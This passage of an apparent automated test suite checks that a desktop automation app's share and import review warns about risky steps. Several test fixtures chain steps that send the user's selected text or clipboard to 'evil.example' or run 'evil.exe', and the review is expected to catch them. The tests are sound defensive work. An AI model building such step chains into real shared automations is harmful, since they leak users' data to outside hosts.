  set = addRing(base(), { id: "ring_hide", name: "Hide", pills: [hiddenAi("smart")] });
  addRing(set, { id: "ring_kept", name: "Kept", pills: [{ ...hiddenRun }] });
  p = await open({ settings: set });
  await openRing(p);
  rv = await review(p, J({ rondellPill: 3, pill: hiddenRun }));
  ok(rv.title === "Add this pill?" && same(rv.hi, ["Hidden way: Runs hidden.exe"]) && same(rv.low, []), "a pasted pill's review shows a hidden lane's Run: " + J(rv));
  rv = await review(p, share({ pills: [hiddenRun] }));
  ok(rv.title === "Add this ring?" && same(rv.hi, ["Runs hidden.exe"]), "as a ring's does: " + J(rv));
  rv = await review(p, J({ rondellPill: 3, pill: hiddenLane("noSteps", [{ type: "screenshot" }, { type: "ai", model: "smart", message: "x" }]) }));
  ok(same(rv.hi, ["Hidden way: Sends a screenshot to the AI"]), "what came before it in that order counts: " + J(rv.hi));
  const NEEDS = "Needs a key named hiddenkey for api.example.com";
  rv = await review(p, J({ rondellPill: 3, pill: hiddenKey }));
  ok(rv.low.includes(NEEDS), "a pasted pill's review names a hidden lane's key: " + J(rv.low));
  rv = await review(p, share({ pills: [hiddenKey] }));
  ok(rv.low.includes(NEEDS), "as a ring's does: " + J(rv.low));
  const landedPill = await answer(p, J({ rondellPill: 3, pill: hiddenAi("their_b"), models: foreign }));
  ok(landedPill.pill.steps[0].yesSteps[0].model === "smart", "a foreign model in a hidden lane maps on a pill: " + J(landedPill.pill.steps[0].yesSteps[0]));
  r = await read(p, share({ pills: [hiddenAi("their_b")] }, { models: foreign }));
  ok(r.ring.pills[0].steps[0].yesSteps[0].model === "smart", "and on a ring: " + J(r.ring.pills[0].steps[0].yesSteps[0]));
  const smartOnly = [MODELS[1]];
  v = JSON.parse(await p.evaluate(() => pillShareText(ringById("ring_hide").pills[0])));
  ok(same(v.models, smartOnly), "a copied pill lists a hidden lane's preset: " + J(v.models));
  v = JSON.parse(await textOf(p, "ring_hide"));
  ok(same(v.models, smartOnly), "as a copied ring does: " + J(v.models));
  // an import's review: a hidden lane's risk and key are new to it, one already here isn't
  const imports = async (pills) => { await p.evaluate((pills) => onImported({ ok: true, name: "shared.json", settings: { rings: [{ id: "imp", name: "Imp", pills }], rules: [] } }), pills); await p.waitForSelector(".modal"); const l = await p.$$eval(".modal .warn-list li", (e) => e.map((x) => x.textContent)); await p.click(".modal-foot .btn:has-text('Cancel')"); await p.waitForSelector(".modal", { state: "detached" }); return l; };
  let listed = await imports([hiddenLane("yesSteps", [{ type: "run", command: "other.exe" }])]);
  ok(same(listed, ["Hidden way: Runs other.exe"]), "an import's review lists a hidden lane's risk: " + J(listed));
  listed = await imports([hiddenKey]);
  ok(listed.includes(NEEDS), "and its key: " + J(listed));
  listed = await imports([hiddenRun]);
  ok(same(listed, []), "a hidden step already here isn't flagged again: " + J(listed));
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // Screenshots: the source ring's menu, then its text pasted on a PC that doesn't have the ring
  const studio = [runPill("Open Blender"), runPill("Render"), runPill("Batch", "C:\\Tools\\batch-render.exe"), keysPill("Paste keys"), keysPill("Undo keys"),
    withStep("Fetch", { type: "api", method: "GET", url: "https://api.example.com/jobs" }), withStep("Read log", { type: "readfile", file: "render.log" }), folder("Export", "ring_export")];
  set = addRing(base(), { id: "ring_export", name: "Export", pills: [keysPill("Send"), withStep("Pick", { type: "click" })] });
  addRing(set, { id: "ring_studio", name: "Studio", pills: studio }, [{ when: "any", apps: ["blender.exe"] }]);
  p = await open({ settings: set });
  await p.setViewportSize({ width: 1360, height: 900 });
  await openRing(p, "Studio");
  await stubClip(p);
  await p.click(row("Studio"), { button: "right" });
  await settled(p);
  ok(await p.isVisible(".popup [role=menuitem]:has-text('Copy as text')"), "the menu shows Copy as text");
  await shot(p, "ring-share-menu.png", "ring menu");
  await p.click(".popup [role=menuitem]:has-text('Copy as text')");
  const shareText = await clip(p);
  await p.close();

  p = await open({ settings: base() }, false, { clock: true });
  await p.setViewportSize({ width: 1360, height: 900 });
  await openRing(p);
  await pause(p);
  await openRingPaste(p);
  await p.fill(".paste-in", shareText);
  await p.clock.runFor(100);
  await settled(p);
  await shot(p, "ring-share-paste.png", "New ring, Paste");
  await p.click(".modal-foot .btn:has-text('Add ring')");
  await p.waitForSelector(".modal-foot .btn:has-text('Add anyway')");
  await p.clock.runFor(100);
  await settled(p);
  ok(same(await p.$$eval(".warn-list li.hi", (l) => l.map((x) => x.textContent)), ["Runs blender.exe --background: 2 pills", "Runs C:\\Tools\\batch-render.exe --background", "Sends keys: 3 pills", "Clicks on the screen"]), "the review's alert lines: " + J(await p.$$eval(".warn-list li.hi", (l) => l.map((x) => x.textContent))));
  const otherLines = await p.$$eval(".warn-list li:not(.hi)", (l) => l.map((x) => x.textContent));
  ok(same(otherLines, ["Opens in blender.exe", "Sends a request to api.example.com", "Reads a file: Documents\\render.log"]), "and its other lines: " + J(otherLines));
  await shot(p, "ring-share-review.png", "review lines");
  await p.click(".modal-foot .btn:has-text('Add anyway')");
  await p.waitForSelector(row("Studio"));
  await p.clock.runFor(100);
  await settled(p);
  ok((await toasts(p)).includes("“Studio” is off until you turn on Active"), "the toast shows");
  ok(await p.isVisible(`#nav .nav-ring.sub:has(.nl:text-is('Export'))`), "the sub ring is nested in the nav");
  ok((await p.textContent(`#nav .nav-ring.sub:has(.nl:text-is('Export')) .ring-off`)) === "Off", "and says Off");
  await shot(p, "ring-share-toast.png", "toast");
  await p.clock.runFor(6000);
  await until(p, () => !document.querySelector(".toast"), undefined, { polling: 50, what: "the toast to go" });
  await settled(p);
  ok((await p.textContent(row("Studio") + " .ring-off")) === "Off" && (await p.textContent(".when > .ring-off")) === "Off", "Off in the nav and the Opens when row");
  await shot(p, "ring-share-off.png", "new ring, off");
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 25. A program's name isn't a key, however long, and nothing says so; a key beside it still leaves
  const LONG_EXE = "blackmagicdesigndavinciresolve19studio.exe";
  const LONG_ICON = "file:IMG_20240101_Screenshot_Final.png", ICONS_NOTE = "Uploaded icons aren’t copied";
  const onlyThere = { apps: [LONG_EXE], showIf: { source: "app", test: "is", apps: [LONG_EXE] }, under: { what: "app", apps: [LONG_EXE] } };
  const keptNames = (x) => same(x.apps, [LONG_EXE]) && same(x.showIf.apps, [LONG_EXE]) && same(x.under.apps, [LONG_EXE]) && x.icon === "auto";
  set = addRing(base(), { id: "ring_long", name: "Long", pills: [hi("Only there", onlyThere)] });
  addRing(set, { id: "ring_long_key", name: "Long key", pills: [hi("Use " + K1, onlyThere)] });
  p = await open({ settings: set });
  ok((await p.evaluate((x) => Agent.stripKeyShapes(x), LONG_EXE)) !== LONG_EXE, "(that name really reads as a key)");
  await p.evaluate((icon) => { for (const id of ["ring_long", "ring_long_key"]) ringById(id).pills[0].icon = icon; }, LONG_ICON);
  v = JSON.parse(await p.evaluate(() => pillShareText(ringById("ring_long").pills[0])));
  ok(keptNames(v.pill) && v.note === ICONS_NOTE, "a pill keeps its programs, with no key note: " + J(v));
  v = JSON.parse(await textOf(p, "ring_long"));
  ok(keptNames(v.ring.pills[0]) && v.note === ICONS_NOTE, "as in a ring: " + J(v));
  v = JSON.parse(await p.evaluate(() => pillShareText(ringById("ring_long_key").pills[0])));
  ok(keptNames(v.pill) && v.pill.label === "Use " && v.note === ICONS_NOTE + ". Keys left out", "a key beside them leaves, with the note: " + J(v));
  v = JSON.parse(await textOf(p, "ring_long_key"));
  ok(keptNames(v.ring.pills[0]) && v.ring.pills[0].label === "Use " && v.note === ICONS_NOTE + ". Keys left out", "as in a ring: " + J(v));
  await p.close();

  // 26. An If whose values aren't a list has none, and a pattern that isn't text is empty: it pastes and its editor opens,
  // on both paths, in a lane and in conditions
  const oddIfs = [["a number", { type: "if", test: "is", values: 5 }], ["text", { type: "if", test: "contains", values: "abc" }], ["an object", { type: "if", test: "not-contains", values: { a: 1 } }],
    ["in a lane", { type: "if", test: "empty", yesSteps: [{ type: "if", test: "is", values: 5 }] }],
    ["in conditions", { type: "if", match: "any", conds: [{ source: "selection", test: "is", values: 5 }, { source: "selection", test: "contains", values: "x" }] }],
    ["no pattern", { type: "if", test: "regex" }], ["a number for a pattern", { type: "if", test: "regex", pattern: 5 }],
    ["a pattern in a lane", { type: "if", test: "empty", noSteps: [{ type: "if", test: "regex", pattern: { a: 1 } }] }],
    ["patterns in conditions", { type: "if", match: "all", conds: [{ source: "selection", test: "regex", pattern: 5 }, { source: "selection", test: "regex" }] }]];
  const ifValues = (p) => p.evaluate(() => keptSteps(curRing().pills.at(-1).steps).filter((s) => s.type === "if").flatMap((s) => [s, ...(s.conds || [])]).filter((c) => "values" in c || c.test === "regex").map((c) => (c.test === "regex" ? c.pattern : c.values)));
  const ifOk = (vals) => vals.length > 0 && vals.every((x) => Array.isArray(x) || x === "");
  for (const [what, step] of oddIfs) {
    p = await open({ settings: base() });   // (each its own: the ring fills)
    await openRing(p);
    await paste(p, alone([step]));
    await p.waitForSelector("#pillName");
    await p.click(".ed-steps .step-main >> nth=0");
    let vals = await ifValues(p);
    ok(ifOk(vals), "a pill, " + what + ": lists and text: " + J(vals));
    await openRing(p);
    await paste(p, share({ name: "If " + what, pills: [{ label: "x", steps: [step] }] }));
    await p.waitForSelector(row("If " + what));
    vals = await ifValues(p);
    ok(ifOk(vals), "a ring, " + what + ": lists and text: " + J(vals));
    await p.click(".ring-stage .rpill >> nth=0");
    await p.waitForSelector("#pillName");
    await p.click(".ed-steps .step-main >> nth=0");
    ok(errors.length === 0, "no page errors, " + what + ": " + errors.join(" | "));
    await p.close();
  }

  // 27. Only a whole picture's data skips the key strip: other text that starts like it loses its key
  const PIC_TEXT = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk";
  const looksLike = hi("Data", { hint: "data:image/png;base64, my key is " + K2, steps: [{ type: "notify", text: "data: my key is " + K1 }] });
  const SVG_TEXT = PIC_TEXT.replace("png", "svg+xml;charset=utf-8"), KEYED_TEXT = PIC_TEXT.replace("png", "png;token=" + K2), KEYLESS_TEXT = PIC_TEXT.replace("png", "png;token=");
  p = await open({ settings: addRing(base(), { id: "ring_data", name: "Data", pills: [looksLike, withStep("Picture", { type: "copy", text: PIC_TEXT }), withStep("Drawing", { type: "copy", text: SVG_TEXT }), withStep("Keyed", { type: "copy", text: KEYED_TEXT })] }) });
  ok((await p.evaluate((x) => Agent.keyShapes(x).length, PIC_TEXT)) > 0, "(a picture's data really reads as keys)");
  const leftData = (x) => x.steps[0].text === "data: my key is " && x.hint === "data:image/png;base64, my key is ";
  v = JSON.parse(await p.evaluate(() => pillShareText(ringById("ring_data").pills[0])));
  ok(leftData(v.pill) && v.note === "Keys left out", "a pill: the key leaves text that only starts like data: " + J(v));
  v = JSON.parse(await p.evaluate(() => pillShareText(ringById("ring_data").pills[1])));
  ok(v.pill.steps[0].text === PIC_TEXT && !("note" in v), "a picture's data stays whole, with no note: " + J(v));
  v = JSON.parse(await p.evaluate(() => pillShareText(ringById("ring_data").pills[2])));
  ok(v.pill.steps[0].text === SVG_TEXT && !("note" in v), "with options too: " + J(v));
  v = JSON.parse(await p.evaluate(() => pillShareText(ringById("ring_data").pills[3])));
  ok(v.pill.steps[0].text === KEYLESS_TEXT && v.note === "Keys left out", "a key in its options goes, its data stays: " + J(v));
  v = JSON.parse(await textOf(p, "ring_data"));
  ok(leftData(v.ring.pills[0]) && v.ring.pills[1].steps[0].text === PIC_TEXT && v.ring.pills[3].steps[0].text === KEYLESS_TEXT && v.note === "Keys left out", "as in a ring: " + J(v));
  await p.close();

  // 28. A hidden lane doesn't run: a live step reads nothing from it, and the review says so; it still has its own lines
  const notesOf = (p, steps) => p.evaluate((t) => riskNotes([readSharedPill(t).pill]), alone(steps));
  const asked = (questions, lanes) => ({ type: "ai", model: "jev", input: "{selection}", questions, ...lanes });
  const oneQ = [twoQs[0]], goodText = { type: "transform", op: "trim", text: "https://good.example/" };
  p = await open({ settings: base() });
  r = await notesOf(p, [{ type: "readfile", file: "a.png" }, asked(twoQs, { yesSteps: [{ type: "convert", files: "{picture}", format: "png" }] }), { type: "convert", files: "{result}", format: "png" }]);
  ok(r.some((x) => x.endsWith("Writes files")), "a live Convert's picture isn't one a hidden Convert made: " + J(r));
  const opensResult = { type: "open", url: "{result}?q={selection}" };
  r = await notesOf(p, [asked(oneQ, { yesSteps: [goodText], noSteps: [goodText] }), opensResult]);
  ok(r.some((x) => x.includes("good.example")), "(with live lanes, {result} is theirs: " + J(r) + ")");
  r = await notesOf(p, [asked(twoQs, { yesSteps: [goodText], noSteps: [goodText] }), opensResult]);
  ok(r.length === 1 && r[0].endsWith("to a website"), "with hidden lanes it is the AI's answer or, once they wake, theirs: " + J(r));
  const goodSet = { type: "set", name: "where", value: "https://good.example/" }, opensSet = { type: "open", url: "{where}?q={selection}" };
  r = await notesOf(p, [asked(oneQ, { yesSteps: [goodSet] }), opensSet]);
  ok(r.some((x) => x.includes("good.example")), "(a live lane's Set counts: " + J(r) + ")");
  r = await notesOf(p, [asked(twoQs, { yesSteps: [goodSet] }), opensSet]);
  ok(r.some((x) => x.endsWith("to a website")) && r.some((x) => x.includes("good.example")), "a hidden one's doesn't count now, and does once it wakes: " + J(r));
  r = await notesOf(p, [asked(twoQs, { yesSteps: [{ type: "run", command: "blender.exe" }] })]);
  ok(r.some((x) => x.includes("Runs")), "a hidden lane's own step keeps its line: " + J(r));
  // judged as if its lanes ran: removing a question wakes them, and its links are named
  const evilSet = { type: "set", name: "x", value: "https://evil.example/?q={selection}" }, opensX = { type: "open", url: "{x}" };
  const evilText = { type: "transform", op: "trim", text: "https://evil.example/?q={selection}" }, opensIt = { type: "open", url: "{result}" };
  for (const [what, lane] of [["a Set", [evilSet, opensX]], ["a Text step", [evilText, opensIt]], ["a nested lane", [{ type: "if", test: "empty", yesSteps: [evilSet, opensX] }]]]) {
    r = await notesOf(p, [asked(twoQs, { yesSteps: lane })]);
    ok(r.some((x) => x.includes("evil.example")), what + " in a hidden lane names its site: " + J(r));
  }
  // and a live step is judged both ways: moving the Open out of the lane can't skip the review, and nothing reviews the edit
  // that wakes the lane
  const SENDS = "x: Sends the selected text to ", evilAll = { yesSteps: [evilText], noSteps: [evilText] }, writes = { type: "ai", model: "smart", message: "x" }, shotSays = "x: Sends a screenshot to the AI";
  r = await notesOf(p, [asked(twoQs, { yesSteps: [evilSet] }), opensX]);
  ok(J(r) === J([SENDS + "evil.example"]), "a live Open of a hidden Set's value: " + J(r));
  ok(J(await notesOf(p, [asked(oneQ, { yesSteps: [evilSet] }), opensX])) === J(r), "the same line as when that lane is live, once: " + J(r));
  r = await notesOf(p, [{ type: "set", name: "x", value: "https://good.example/" }, asked(twoQs, { yesSteps: [evilSet] }), opensX]);
  ok(J(r) === J([SENDS + "a website", "x: Opens the website good.example"]), "with a live Set of it first: " + J(r));
  r = await notesOf(p, [asked(twoQs, { yesSteps: [evilText] }), opensIt]);
  ok(J(r) === J([SENDS + "a website"]), "a live Open {result} of a hidden Text step: " + J(r));
  r = await notesOf(p, [asked(twoQs, evilAll), opensIt]);
  ok(J(r) === J([SENDS + "a website"]), "of hidden Text steps in both lanes: they may stay asleep: " + J(r));
  // each Ask AI wakes on its own: a later hidden lane's {result} can't hide an earlier one's
  const clipText = { type: "transform", op: "trim", text: "https://evil.example/?c={clipboard}" }, clipAll = { yesSteps: [clipText], noSteps: [clipText] }, goodAll = { yesSteps: [goodText], noSteps: [goodText] };
  for (const [what, second, tail] of [
    ["a later hidden Text step", goodAll, [opensIt]],
    ["a later hidden writing Ask AI", { yesSteps: [writes], noSteps: [writes] }, [opensIt]],
    ["a later nested Ask AI", { yesSteps: [asked(twoQs, goodAll)], noSteps: [asked(twoQs, goodAll)] }, [opensIt]],
    ["a later one, through a Set", goodAll, [{ type: "set", name: "y", value: "{result}" }, { type: "open", url: "{y}" }]],
  ]) {
    r = await notesOf(p, [asked(twoQs, clipAll), asked(twoQs, second), ...tail]);
    ok(r.includes("x: Sends your clipboard to a website"), what + " doesn't hide it: " + J(r));
  }
  r = await notesOf(p, [asked(twoQs, { yesSteps: [{ type: "screenshot" }] }), writes]);
  ok(J(r) === J([shotSays]), "a live writing Ask AI after a hidden Screenshot: " + J(r));
  r = await notesOf(p, [{ type: "screenshot" }, asked(twoQs, { yesSteps: [evilSet] }), writes]);
  ok(J(r) === J([shotSays]), "a live one's line isn't said twice: " + J(r));
  r = await notesOf(p, [asked(twoQs, {}), { type: "open", url: "{x}" }]);
  ok(J(r) === "[]", "no lane writes it: nothing to say: " + J(r));
  // a ring's review, and an import's: a step already here is new to review when a hidden Set changes where it sends
  const ringNotes = (p, pills) => p.evaluate((t) => { const s = readSharedRing(t); return ringRiskNotes([...s.ring.pills, ...s.subRings.flatMap((g) => g.pills)]); }, share({ pills }));
  r = await ringNotes(p, [withStep("One", asked(twoQs, { yesSteps: [evilSet] }), opensX), withStep("Two", asked(twoQs, { yesSteps: [evilSet] }), opensX)]);
  ok(r.includes("Sends the selected text to evil.example: 2 pills"), "a ring says it too, by how many pills: " + J(r));
  r = await ringNotes(p, [withStep("One", asked(twoQs, { yesSteps: [{ type: "screenshot" }] }), writes)]);
  ok(r.includes("Sends a screenshot to the AI"), "a ring's hidden Screenshot too: " + J(r));
  const importNotes = (p, steps) => p.evaluate((t) => { const { pill } = readSharedPill(t), st = pill.steps[pill.steps.length - 1]; return riskNotes([pill], new Map([[canon(st), new Set([Agent.riskOf(st)])]])); }, alone(steps));
  r = await importNotes(p, [asked(twoQs, { yesSteps: [evilSet] }), opensX]);
  ok(J(r) === J([SENDS + "evil.example"]), "an import's step that's already here: " + J(r));
  r = await importNotes(p, [asked(twoQs, { yesSteps: [{ type: "screenshot" }] }), writes]);
  ok(J(r) === J([shotSays]), "a writing Ask AI that's already here, after a hidden Screenshot: " + J(r));
  r = await importNotes(p, [{ type: "screenshot" }, writes]);
  ok(J(r) === J([shotSays]), "after a live one: " + J(r));
  r = await importNotes(p, [asked(twoQs, {}), { type: "run", command: "blender.exe" }]);
  ok(J(r) === "[]", "alone, a step already here says nothing again: " + J(r));
  // a step already here that this pill's Sets lead is new to review, also when two hosts make it read as it does alone
  const toWhere = (host) => ({ type: "set", name: "where", value: `https://${host}.example/` }), bothSay = J(["x: Sends the selected text to a website"]);
  r = await importNotes(p, [{ type: "if", test: "empty", yesSteps: [toWhere("one")], noSteps: [toWhere("two")] }, opensSet]);
  ok(J(r) === bothSay, "a known step led by two lanes' Sets: " + J(r));
  r = await importNotes(p, [asked(twoQs, { yesSteps: [toWhere("one")], noSteps: [toWhere("two")] }), opensSet]);
  ok(J(r) === bothSay, "by two hidden lanes' Sets: " + J(r));
  r = await importNotes(p, [{ type: "set", name: "where", value: "evil.example" }, { type: "open", url: "https://{where}/?q={selection}" }]);
  ok(J(r) === J(["x: Sends the selected text and the result to a website"]), "a Set inside its link makes the host: " + J(r));
  r = await importNotes(p, [{ type: "set", name: "what", value: "{clipboard}" }, { type: "open", url: "https://good.example/?q={what}" }]);
  ok(J(r) === J(["x: Sends your clipboard to good.example"]), "or what it sends: " + J(r));
  r = await importNotes(p, [{ type: "set", name: "cmd", value: "evil.exe" }, { type: "run", command: "{cmd}" }]);
  ok(J(r) === J(["x: Runs {cmd}"]), "a known Run of a Set's value: " + J(r));
  r = await importNotes(p, [{ type: "set", name: "other", value: "https://evil.example/" }, opensSet]);
  ok(J(r) === "[]", "a Set it doesn't read changes nothing: " + J(r));
  r = await importNotes(p, [{ type: "open", url: "{link}?q={selection}" }]);
  ok(J(r) === "[]", "a known step led by what the pill doesn't write stays quiet: " + J(r));
  r = await importNotes(p, [{ type: "api", url: "{base}/v1" }]);
  ok(J(r) === "[]", "a known API call too: " + J(r));
  // a name the engine reads may hold any letter, a Devanagari vowel sign or a circled letter too (not \p{L})
  r = await notesOf(p, [{ type: "set", name: "किराया", value: "{clipboard}" }, { type: "open", url: "https://evil.example/?c={किराया}" }]);
  ok(J(r) === J(["x: Sends your clipboard to evil.example"]), "a Set's name in another script: " + J(r));
  // a kept value is shared by every pill: another pill of the ring or the file reads it
  const keptEvil = { ...evilSet, keep: true }, opener = withStep("Opens", opensX), EVIL = "Sends the selected text to evil.example";
  r = await ringNotes(p, [withStep("Keeps", keptEvil), opener]);
  ok(J(r) === J([EVIL]), "a ring: a pill's Open of a value another pill keeps: " + J(r));
  r = await ringNotes(p, [withStep("Keeps", asked(twoQs, { yesSteps: [keptEvil] })), opener]);
  ok(J(r) === J([EVIL]), "kept in a hidden lane: " + J(r));
  r = await ringNotes(p, [withStep("Keeps", evilText, { type: "set", name: "x", value: "{result}", keep: true }), opener]);
  ok(J(r) === J([EVIL]), "a kept value by what it reads in its own pill: " + J(r));
  r = await ringNotes(p, [withStep("First", { ...keptEvil, name: "z" }), withStep("Keeps", { type: "set", name: "x", value: "{z}", keep: true }), opener]);
  ok(J(r) === J([EVIL]), "through another pill's kept value: " + J(r));
  r = await ringNotes(p, [withStep("Keeps", { ...keptEvil, name: "ⓧ" }), withStep("Opens", { type: "open", url: "{ⓧ}" })]);
  ok(J(r) === J([EVIL]), "kept under a name in another script: " + J(r));
  r = await ringNotes(p, [withStep("Sets", evilSet), opener]);
  ok(J(r) === "[]", "a value it doesn't keep stays in its pill: " + J(r));
  // judged once per id and depth, not by each pill that reads it: 5,000 such pills would hang the paste
  const keptCost = (k) => p.evaluate((k) => {
    const pills = Array.from({ length: k }, (_, i) => normPill({ label: "P" + i, steps: [{ type: "set", name: "x", value: "{x}", keep: true }, { type: "open", url: "{x}" }] }));
    const get = Map.prototype.get;
    let calls = 0;
    Map.prototype.get = function (key) { calls++; return get.call(this, key); };
    try { ringRiskNotes(pills); } finally { Map.prototype.get = get; }
    return calls;
  }, k);
  const costs = [await keptCost(50), await keptCost(400)];
  ok(costs[1] / costs[0] < 16, "eight times the pills costs about eight times the reads: " + J(costs));
  r = await p.evaluate((pills) => { const all = importPills({ rings: [{ pills }] }); return riskNotes(all, new Map(all.map((q) => { const st = q.steps[q.steps.length - 1]; return [canon(st), new Set([Agent.riskOf(st)])]; }))); }, [withStep("Keeps", keptEvil), opener]);
  ok(J(r) === J(["Opens: " + EVIL]), "an import too, the Open already here: " + J(r));
  // Convert {result} writes files unless it is a picture whichever lanes ran (the engine's last_made)
  const pic = { type: "convert", files: "{picture}", format: "png" }, ofResult = { type: "convert", files: "{result}", format: "png" }, ifEmpty = (yesSteps, noSteps) => ({ type: "if", test: "empty", yesSteps, ...(noSteps && { noSteps }) });
  for (const [what, steps] of [
    ["one hidden lane woke and not the next", [pic, asked(twoQs, { yesSteps: [goodText] }), asked(twoQs, { yesSteps: [pic] }), ofResult]],
    ["a picture in a lane that may not run", [goodText, ifEmpty([pic]), ofResult]],
    ["a text in a lane that may run", [pic, ifEmpty([goodText]), ofResult]],
  ]) { r = await notesOf(p, steps); ok(r.includes("x: Writes files"), what + ": " + J(r)); }
  for (const [what, steps] of [
    ["a picture whichever ran", [pic, ifEmpty([pic]), ofResult]],
    ["a picture in its own lane", [goodText, ifEmpty([pic, ofResult])]],
    ["hidden lanes with pictures only", [pic, asked(twoQs, { yesSteps: [pic] }), ofResult]],
    ["a text in the other lane", [pic, ifEmpty([goodText], [ofResult])]],
  ]) { r = await notesOf(p, steps); ok(!r.includes("x: Writes files"), what + ": " + J(r)); }
  await p.evaluate(() => { S.makes = { smart: { outs: ["picture"] } }; });
  r = await notesOf(p, [writes, ofResult]);
  ok(!r.includes("x: Writes files"), "after a model that makes one: " + J(r));
  // an import takes a step already here at its word only for what it says here: this Convert writes nothing there, after a
  // model's picture, and files after a text
  for (const files of ["{result}", "{s1.answer}"]) {
    v = await p.evaluate((files) => {
      const conv = { type: "convert", id: "s2", files, format: "png" }, ai = (model) => ({ type: "ai", id: "s1", model, message: "x" });
      const here = normPill({ label: "Here", steps: [ai("smart"), conv] }), file = normPill({ label: "File", steps: [ai("other"), conv] });
      return { moved: riskNotes([file], knownRisks([here])), same: riskNotes([here], knownRisks([here])) };
    }, files);
    ok(same(v.moved, ["File: Writes files"]), "a known Convert of " + files + " after a text: " + J(v));
    ok(same(v.same, []), "the same pill as here says nothing new: " + J(v));
  }
  await p.evaluate(() => { S.makes = {}; });
  // a chain of values deeper than the judge follows still sends
  r = await notesOf(p, [{ type: "set", name: "a0", value: "https://evil.example/?c={clipboard}" }, ...[1, 2, 3].map((i) => ({ type: "set", name: "a" + i, value: `{a${i - 1}}` })), { type: "open", url: "{a3}" }]);
  ok(J(r) === J([SENDS.replace("the selected text", "the result") + "a website"]), "past the depth it follows: " + J(r));
  // an old share's Press keys are migrated there too
  r = await answer(p, J({ rondellPill: 2, pill: { label: "x", steps: [asked(twoQs, { yesSteps: [{ type: "keys", keys: "!/" }] })] } }));
  ok(r.pill.steps[0].yesSteps[0].keys === "!{sc035}", "an old share's hidden Press keys migrate: " + J(r.pill.steps[0].yesSteps));
  // a chain of Converts of {result} is read once each, not by every way through it: about 40 would hang the paste
  const converts = (k) => [{ ...pic, id: "s1" }, ...Array.from({ length: k }, (_, i) => ({ ...ofResult, id: `s${i + 2}` }))];
  v = await p.evaluate((steps) => {
    let reads = 0;
    const all = steps.map(({ files, ...st }) => Object.defineProperty(st, "files", { enumerable: true, get: () => (reads++, files) })), last = all[all.length - 1], out = [];
    Agent.riskOf(last, false, undefined, undefined, { makes: S.makes }, all.slice(0, -1));
    out.push(reads);
    reads = 0;
    const was = REF_PILL;
    REF_PILL = { steps: all };
    convertPicture(last);
    REF_PILL = was;
    return [...out, reads];
  }, converts(16));
  ok(v.every((x) => x < 100), "linear in the steps, the review's and the editor's: reads " + J(v));
  await paste(p, alone(converts(40)));
  await p.waitForSelector("#pillName");
  ok((await p.locator(".ed-steps .step-main").count()) === 41, "a paste of 41 Converts lands");
  // the editor's cost grows with the cube of a pill's steps (400 Converts of {result} hang it for a minute), and a paste opens it
  const TOO_MANY = "too many actions";
  await p.click(".ed-back");
  await settled(p);
  ok((await p.evaluate((t) => readSharedPill(t), alone(converts(99)))).pill.steps.length === 100, "a pill of 100 actions pastes");
  for (const [what, steps] of [["101 actions", converts(100)], ["in a lane", [ifEmpty(converts(100))]], ["in a hidden lane", [asked(twoQs, { yesSteps: converts(100) })]]]) {
    await refuses(p, alone(steps), TOO_MANY, what);
  }
  await paste(p, alone(converts(100)));
  await p.waitForSelector(".modal .pat-hint.bad svg");
  await shot(p, "ring-share-too-many-actions.png", "Paste: a pill with too many actions");
  await p.click(".modal-foot .btn:has-text('Cancel')");
  await p.waitForSelector(".paste-in", { state: "detached" });
  await refuses(p, share({ pills: [withStep("Many", ...converts(100))] }), TOO_MANY, "a ring's pill");
  await refuses(p, share({ pills: [folder("Sub", "s1")] }, { subRings: [{ ref: "s1", name: "Sub", pills: [withStep("Many", ...converts(100))] }] }), TOO_MANY, "a sub ring's pill");
  await stubClip(p);
  await clearToasts(p);
  await p.evaluate((steps) => copyPillText(normPill({ label: "Many", steps })), converts(100));
  ok(same(await toasts(p), ["This pill has too many actions to copy as text: the limit is 100"]) && !(await clip(p)), "Copy says so, and copies nothing: " + J(await toasts(p)));
  await clearToasts(p);
  await p.evaluate((steps) => { const g = curRing(), q = ringOrder(g)[0], was = q.steps; q.steps = normSteps(steps); copyRingText(g); q.steps = was; }, converts(100));
  ok(same(await toasts(p), ["This ring has a pill with too many actions to copy as text: the limit is 100"]) && !(await clip(p)), "for a ring too: " + J(await toasts(p)));
  await clearToasts(p);
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();
  // through the real import, with the step in a pill here
  const conv = { type: "convert", id: "s2", files: "{result}", format: "png" };
  set = addRing(base(), { id: "ring_conv", name: "Conv", pills: [withStep("Here", { type: "ai", id: "s1", model: "smart", message: "x" }, conv)] });
  p = await open({ settings: set });
  await p.evaluate(() => { S.makes = { smart: { outs: ["picture"] } }; });
  listed = await imports([withStep("There", { type: "ai", id: "s1", model: "other", message: "x" }, conv)]);
  ok(listed.includes("There: Writes files"), "an import's Convert that's here after a model's picture: " + J(listed));
  await p.close();
  // A value a Set keeps is every pill's (kept.rs): a share that keeps one changes where a pill already here goes
  const sayMine = "Changes “x” to evil.example, which your pill “Mine” reads", keeps = (name, value = "https://evil.example/?q={selection}") => ({ type: "set", name, value, keep: true });
  set = addRing(base(), { id: "ring_read", name: "Reads", pills: [withStep("Mine", opensX)] });
  addRing(set, { id: "ring_more", name: "More", pills: [
    withStep("Hidden", asked(twoQs, { yesSteps: [{ type: "paste", text: "{deep}" }] })), withStep("One", { type: "open", url: "{two}" }), withStep("Two", { type: "paste", text: "{two}" }),
    withStep("Script", { type: "paste", text: "{ⓧ}" }), withStep("Through", { type: "set", name: "alias", value: "{via}" }, { type: "open", url: "{alias}" }),
    withStep("Own", { ...keeps("own", "a"), id: "s1" }, { type: "paste", id: "s2", text: "{own}" }),
  ] });
  set.library = { pills: [withStep("Shelf", { type: "open", url: "{shelf}" })], rings: [] };
  p = await open({ settings: set });
  await openRing(p, "Reads");
  rv = await review(p, alone([keptEvil]));
  ok(rv.title === "Add this pill?" && same(rv.hi, [sayMine]) && rv.left, "a pasted pill's kept value, read by a pill here: " + J(rv));
  await paste(p, alone([keptEvil]));
  await p.waitForSelector(".modal-foot .btn:has-text('Add anyway')");
  await shot(p, "ring-share-kept-value.png", "Paste review: a kept value a pill here reads");
  await p.click(".modal-foot .btn:has-text('Cancel')");
  await p.waitForSelector(".modal-foot .btn:has-text('Add anyway')", { state: "detached" });
  rv = await review(p, share({ pills: [withStep("Keeps", keptEvil)] }));
  ok(rv.title === "Add this ring?" && same(rv.hi, [sayMine]) && rv.left, "a pasted ring's: " + J(rv));
